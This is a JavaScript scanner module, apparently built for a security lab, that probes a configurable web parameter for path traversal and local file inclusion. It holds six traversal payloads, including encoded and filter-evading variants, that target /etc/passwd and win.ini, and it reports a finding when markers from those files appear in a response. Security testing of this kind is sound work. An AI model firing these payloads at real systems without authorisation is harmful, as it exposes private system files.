'use strict';

const MARKERS = [
  { re: /root:x:0:0:/, label: 'Linux /etc/passwd' },
  { re: /\[extensions\]/i, label: 'Windows win.ini' },
  { re: /lab-web-01/, label: 'hostname' },
  { re: /APP_ENV=lab/, label: 'process environment' },
];

module.exports = {
  id: 'lfi-traversal',
  name: 'Local file inclusion / path traversal',
  category: 'Injection',
  severity: 'High',
  description: 'Feeds traversal payloads into a file parameter and looks for known file markers. Includes the encoded and filter-evasion variants that slip past a single strip or decode pass.',
  tags: ['lfi', 'traversal', 'file-read'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/lfi', placeholder: '/download' },
    { name: 'param', label: 'Parameter', default: 'file', placeholder: 'file' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/lfi');
    const param = String(ctx.params.param || 'file');
    const payloads = [
      '../../../../etc/passwd',
      '....//....//....//etc/passwd',
      '..%2f..%2f..%2f..%2fetc%2fpasswd',
      '../../../../windows/win.ini',
      '/etc/passwd',
      '..%252f..%252f..%252fetc%252fpasswd',
    ];
    for (const payload of payloads) {
      const url = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(payload)}`;
      const res = await ctx.http(url);
      if (!res.ok) { ctx.log(`${payload}: ${res.error}`); continue; }
      const hit = MARKERS.find((marker) => marker.re.test(res.body));
      ctx.log(`${payload} → ${res.status}${hit ? ` · ${hit.label}` : ''}`);
      if (!hit) continue;
      ctx.finding({
        severity: 'High',
        title: `Path traversal in "${param}" (${hit.label})`,
        endpoint: res.url,
        param,
        payload,
        confidence: 'confirmed',
        evidence: { status: res.status, marker: hit.label, sample: String(res.body).slice(0, 500) },
      });
      return;
    }
  },
};
